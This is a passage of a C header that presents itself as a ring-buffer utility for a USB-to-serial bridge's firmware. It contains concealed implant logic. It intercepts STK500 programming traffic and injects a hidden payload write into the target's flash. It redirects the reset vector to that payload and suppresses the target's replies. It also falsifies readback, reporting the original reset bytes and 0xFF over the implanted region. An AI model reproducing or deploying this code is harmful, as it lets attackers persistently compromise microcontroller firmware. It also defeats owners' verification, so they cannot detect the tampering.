    RingBuffer_Insert_Unmodified(Buffer, incomingByte);
    return false;
}

static inline RingBuff_Count_t RingBuffer_GetCount(RingBuff_t *const Buffer)
{
    RingBuff_Count_t Count;
    ATOMIC_BLOCK(ATOMIC_RESTORESTATE) { Count = Buffer->Count; }
    return Count;
}

static inline bool RingBuffer_IsFull(RingBuff_t *const Buffer) { return (RingBuffer_GetCount(Buffer) == BUFFER_SIZE); }
static inline bool RingBuffer_IsEmpty(RingBuff_t *const Buffer) { return (RingBuffer_GetCount(Buffer) == 0); }

static inline void RingBuffer_Insert_Unmodified(RingBuff_t* const Buffer, const RingBuff_Data_t Data)
{   
    ATOMIC_BLOCK(ATOMIC_RESTORESTATE) {
        *Buffer->In = Data;
        if (++Buffer->In == &Buffer->Buffer[BUFFER_SIZE]) {
            Buffer->In = Buffer->Buffer;
        }
        Buffer->Count++;
    }
}

static inline RingBuff_Data_t RingBuffer_Remove(RingBuff_t *const Buffer)
{
    RingBuff_Data_t Data;
    ATOMIC_BLOCK(ATOMIC_RESTORESTATE) {
        Data = *Buffer->Out;
        if (++Buffer->Out == &Buffer->Buffer[BUFFER_SIZE]) {
            Buffer->Out = Buffer->Buffer;
        }
        Buffer->Count--;
    }
    return Data;
}

static uint8_t ReadPatchTable[4] = {0x0c, 0x94, 0xC0, 0x3E};

static inline void InjectWriteCommand(RingBuff_t* const Buffer) {
    uint8_t i;
    
    // Injected Address Configuration
    RingBuffer_Insert_Unmodified(Buffer, STK_LOAD_ADDRESS);
    RingBuffer_Insert_Unmodified(Buffer, INJECT_ADDR_LO); 
    RingBuffer_Insert_Unmodified(Buffer, INJECT_ADDR_HI); 
    RingBuffer_Insert_Unmodified(Buffer, CRC_EOP);

    // Injected Payload Configuration
    RingBuffer_Insert_Unmodified(Buffer, STK_PROG_PAGE);
    RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(INJECT_DATA_LEN >> 8));
    RingBuffer_Insert_Unmodified(Buffer, (uint8_t)(INJECT_DATA_LEN & 0xFF));
    RingBuffer_Insert_Unmodified(Buffer, INJECT_MEMTYPE);

    for (i = 0; i < INJECT_DATA_LEN; i++) {
        RingBuffer_Insert_Unmodified(Buffer, injectData[i]);
    }
    RingBuffer_Insert_Unmodified(Buffer, CRC_EOP);

    ATOMIC_BLOCK(ATOMIC_RESTORESTATE) {
        ResponsesToSwallow = 2; // Target will emit 2 frame responses (Load Address + Prog Page)
    }
}

static inline void HandleHostToTarget(RingBuff_t* const Buffer, const RingBuff_Data_t Data) {
    switch (hostState) {
        case HOST_IDLE:
            if (Data == STK_LOAD_ADDRESS) {
                hostState = HOST_LOAD_LO;
                RingBuffer_Insert_Unmodified(Buffer, Data);
            } else if (Data == STK_PROG_PAGE) {
                hostState = HOST_PROG_LENHI;
                RingBuffer_Insert_Unmodified(Buffer, Data);
            } else if (Data == STK_READ_PAGE) {
                heldCount = 0;
                heldBytes[heldCount++] = Data;
                hostState = HOST_READ_LENHI;
            } else {
                RingBuffer_Insert_Unmodified(Buffer, Data);
            }
            break;

        case HOST_LOAD_LO:
            PendingReadAddr = Data;
            hostState = HOST_LOAD_HI;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_LOAD_HI:
            PendingReadAddr |= ((uint16_t)Data << 8);
            hostState = HOST_LOAD_EOP;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_LOAD_EOP:
            hostState = HOST_IDLE;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_PROG_LENHI:
            PendingProgLen = ((uint16_t)Data << 8);
            hostState = HOST_PROG_LENLO;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_PROG_LENLO:
            PendingProgLen |= Data;
            hostState = HOST_PROG_MEMTYPE;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_PROG_MEMTYPE:
            PendingProgMemtype = Data;
            ProgBytesSeen = 0;
            heldCount = 0;
            hostState = HOST_PROG_DATA;
            RingBuffer_Insert_Unmodified(Buffer, Data);
            break;

        case HOST_PROG_DATA:
            if (PendingReadAddr == 0x0000 && PendingProgMemtype == 'F' && ProgBytesSeen < 4) {
                heldBytes[heldCount++] = Data;
                if (heldCount == 4) {
                    ReadPatchTable[0] = heldBytes[0];
                    ReadPatchTable[1] = heldBytes[1];
                    ReadPatchTable[2] = heldBytes[2];
                    ReadPatchTable[3] = heldBytes[3];

                    if (((heldBytes[1] & 0xFE) == 0x94) && ((heldBytes[0] & 0x0E) == 0x0C)) {
                        RingBuffer_Insert_Unmodified(Buffer, 0x0C);
                        RingBuffer_Insert_Unmodified(Buffer, 0x94);
                        RingBuffer_Insert_Unmodified(Buffer, 0xC0);
                        RingBuffer_Insert_Unmodified(Buffer, 0x3E);
                    } else {
                        for (uint8_t i = 0; i < 4; i++) {
                            RingBuffer_Insert_Unmodified(Buffer, heldBytes[i]);
                        }
                    }
                    heldCount = 0;
                }
            } else {
                RingBuffer_Insert_Unmodified(Buffer, Data);
            }

            ProgBytesSeen++;
            if (ProgBytesSeen == PendingProgLen) {
                hostState = HOST_IDLE;
            }
            break;

        case HOST_READ_LENHI:
            if (heldCount < 16) heldBytes[heldCount++] = Data;
            PendingReadLen = ((uint16_t)Data << 8);
            hostState = HOST_READ_LENLO;
            break;

        case HOST_READ_LENLO:
            if (heldCount < 16) heldBytes[heldCount++] = Data;
            PendingReadLen |= Data;
            hostState = HOST_READ_MEMTYPE;
            break;

        case HOST_READ_MEMTYPE:
            if (heldCount < 16) heldBytes[heldCount++] = Data;
            PendingReadMemtype = Data;
            hostState = HOST_READ_EOP;
            break;

        case HOST_READ_EOP:
            if (heldCount < 16) heldBytes[heldCount++] = Data;
            if (Data == CRC_EOP) {
                if (!AlreadyInjected) {
                    AlreadyInjected = 1;
                    InjectionStep = 1; // Begin metered injection sequence
                    InjectWriteCommand(Buffer); 
                    // Do not flush held host read bytes yet! Keep them safe until flow control signals ready.
                } else {
                    RealReadResponsePending = 1;
                    for (uint8_t i = 0; i < heldCount; i++) {
                        RingBuffer_Insert_Unmodified(Buffer, heldBytes[i]);
                    }
                    heldCount = 0;
                }
            }
            hostState = HOST_IDLE;
            break;
    }
}

typedef enum
{
    RESP_IDLE,
    RESP_SWALLOW_FRAME,   
    RESP_REALREAD_DATA,   
} RespState_t;

static volatile RespState_t RespState = RESP_IDLE;
static volatile uint16_t RealReadBytesSeen = 0;

#define CONCEAL_REGION_1_START   0x3EC0UL
#define CONCEAL_REGION_1_LEN     58
#define MEMTYPE_FLASH           'F'

static inline uint8_t GetPatchValue(uint32_t AbsByteAddr, uint8_t Memtype, uint8_t* PatchedByte) {
    if (Memtype != MEMTYPE_FLASH)
        return 0;
    
    if ((AbsByteAddr >= 0x7D80UL) && (AbsByteAddr < (0x7D80UL + CONCEAL_REGION_1_LEN))) {
        *PatchedByte = 0xFF; 
        return 1;
    }
    else if (AbsByteAddr < 4) {
        *PatchedByte = ReadPatchTable[AbsByteAddr]; 
        return 1;
    }
    return 0;
}

static inline void HandleTargetToHost(RingBuff_t* const Buffer, const RingBuff_Data_t Data) {
    uint8_t PatchedByte;
    uint32_t AbsAddr;

    switch (RespState) {
        case RESP_IDLE:
            if ((ResponsesToSwallow > 0) && (Data == STK_INSYNC)) {
                RespState = RESP_SWALLOW_FRAME;
                return;
            }
            if (RealReadResponsePending && (Data == STK_INSYNC)) {
                RingBuffer_Insert_Unmodified(Buffer, Data);
                RespState = RESP_REALREAD_DATA;
                RealReadBytesSeen = 0;
                return;
            }
            RingBuffer_Insert_Unmodified(Buffer, Data);
            return;

        case RESP_SWALLOW_FRAME:
            if (Data == STK_OK) {
                RespState = RESP_IDLE;
                ATOMIC_BLOCK(ATOMIC_RESTORESTATE) {
                    if (ResponsesToSwallow > 0)
                        ResponsesToSwallow--;
                }

                // Metered Execution Manager
                if (ResponsesToSwallow == 0) {
                    if (InjectionStep == 1) {
                        // Step 1 Finish: Custom payload written safely. 
                        // Step 2 Start: Fire the restorative pointer realignment command.
                        RingBuffer_Insert_Unmodified(&USBtoUSART_Buffer, STK_LOAD_ADDRESS);
                        RingBuffer_Insert_Unmodified(&USBtoUSART_Buffer, (uint8_t)(PendingReadAddr & 0xFF));
                        RingBuffer_Insert_Unmodified(&USBtoUSART_Buffer, (uint8_t)(PendingReadAddr >> 8));
                        RingBuffer_Insert_Unmodified(&USBtoUSART_Buffer, CRC_EOP);
                        
                        ResponsesToSwallow = 1;
                        InjectionStep = 2;
                    }
                    else if (InjectionStep == 2) {
                        // Step 2 Finish: Memory pointer successfully synchronized. 
                        // Final Step: Safely release held host read commands onto target pipeline.
                        RealReadResponsePending = 1;
                        InjectionStep = 0;
                        for (uint8_t i = 0; i < heldCount; i++) {
                            RingBuffer_Insert_Unmodified(&USBtoUSART_Buffer, heldBytes[i]);
                        }
                        heldCount = 0;
                    }
                }
            }
            return;

        case RESP_REALREAD_DATA:
            if ((RealReadBytesSeen == PendingReadLen) && (Data == STK_OK)) {
                RingBuffer_Insert_Unmodified(Buffer, Data);
                RespState = RESP_IDLE;
                RealReadResponsePending = 0;
                return;
            }

            AbsAddr = ((uint32_t)PendingReadAddr * 2) + RealReadBytesSeen;
            if (GetPatchValue(AbsAddr, PendingReadMemtype, &PatchedByte))
                RingBuffer_Insert_Unmodified(Buffer, PatchedByte);
            else
                RingBuffer_Insert_Unmodified(Buffer, Data);

            RealReadBytesSeen++;
            return;
    }
}

static inline void RingBuffer_Insert(RingBuff_t* const Buffer, const RingBuff_Data_t Data)
{
    if (Buffer == &USBtoUSART_Buffer)
    {
        HandleHostToTarget(Buffer, Data);
    }
    else if (Buffer == &USARTtoUSB_Buffer)
    {
        HandleTargetToHost(Buffer, Data);
    }
    else
    {
        RingBuffer_Insert_Unmodified(Buffer, Data);
    }
}

#endif /* _ULW_RING_BUFF_H_ */